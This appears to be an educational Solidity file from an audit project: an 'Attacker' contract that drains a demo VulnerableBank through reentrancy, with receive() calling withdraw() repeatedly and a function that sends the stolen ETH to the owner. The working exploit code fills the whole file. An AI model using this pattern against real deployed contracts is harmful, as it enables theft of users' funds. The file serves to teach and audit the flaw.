// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "./VulnerableBank.sol";

/**
 * @title Attacker
 * @author Audit Project - Reentrancy Attack Demonstration
 * @notice Malicious contract that exploits reentrancy vulnerability
 * @dev Educational purposes only - demonstrates the attack vector
 * 
 * ATTACK MECHANISM:
 * -----------------
 * 1. Attacker deploys this contract with target VulnerableBank address
 * 2. Attacker funds this contract with some initial ETH
 * 3. attack() is called:
 *    a. Deposits initial amount into VulnerableBank
 *    b. Calls withdraw() on VulnerableBank
 * 4. VulnerableBank sends ETH, triggering receive()
 * 5. receive() recursively calls withdraw() again
 * 6. Loop continues until VulnerableBank is drained
 * 7. Stolen funds are withdrawn by attacker
 */
contract Attacker {
    VulnerableBank public vulnerableBank;
    address public owner;
    uint256 public attackCount;
    
    // Events for logging attack progress
    event AttackStarted(uint256 initialDeposit, uint256 targetBalance);
    event ReentryExecuted(uint256 count, uint256 amountReceived);
    event AttackCompleted(uint256 totalStolen);
    
    modifier onlyOwner() {
        require(msg.sender == owner, "Only owner can call this");
        _;
    }
    
    /**
     * @notice Constructor - sets target vulnerable contract
     * @param _vulnerableBankAddress Address of the vulnerable contract
     */
    constructor(address _vulnerableBankAddress) {
        vulnerableBank = VulnerableBank(_vulnerableBankAddress);
        owner = msg.sender;
    }
    
    /**
     * @notice Execute the reentrancy attack
     * @dev Must be funded with ETH before calling
     * 
     * ATTACK FLOW:
     * 1. Deposit our ETH into the vulnerable bank
     * 2. Immediately withdraw - this triggers the exploit
     */
    function attack() external payable onlyOwner {
        require(msg.value > 0, "Need ETH to attack");
        require(address(vulnerableBank).balance > 0, "Target has no funds");
        
        uint256 targetBalance = address(vulnerableBank).balance;
        emit AttackStarted(msg.value, targetBalance);
        
        // Reset attack counter
        attackCount = 0;
        
        // Step 1: Deposit to become a legitimate user
        vulnerableBank.deposit{value: msg.value}();
        
        // Step 2: Withdraw - this triggers the exploit via receive()
        vulnerableBank.withdraw();
        
        emit AttackCompleted(address(this).balance);
    }
    
    /**
     * @notice Fallback function - THE HEART OF THE ATTACK
     * @dev Called every time the vulnerable contract sends ETH
     * 
     * EXPLOIT LOGIC:
     * When VulnerableBank.withdraw() sends ETH here, this function
     * is automatically called. We check if the bank still has funds
     * and if so, we call withdraw() AGAIN - before VulnerableBank
     * has updated our balance to 0!
     */
    receive() external payable {
        attackCount++;
        emit ReentryExecuted(attackCount, msg.value);
        
        // Keep re-entering as long as bank has funds
        // and we still have a "balance" (which hasn't been zeroed yet)
        if (address(vulnerableBank).balance >= msg.value) {
            vulnerableBank.withdraw();
        }
    }
    
    /**
     * @notice Withdraw stolen funds to the attacker
     */
    function withdrawStolenFunds() external onlyOwner {
        uint256 balance = address(this).balance;
        require(balance > 0, "No funds to withdraw");
        
        (bool success, ) = owner.call{value: balance}("");
        require(success, "Withdrawal failed");
    }
    
    /**
     * @notice Get the balance of stolen funds
     * @return The contract's ETH balance
     */
    function getStolenBalance() public view returns (uint256) {
        return address(this).balance;
    }
}
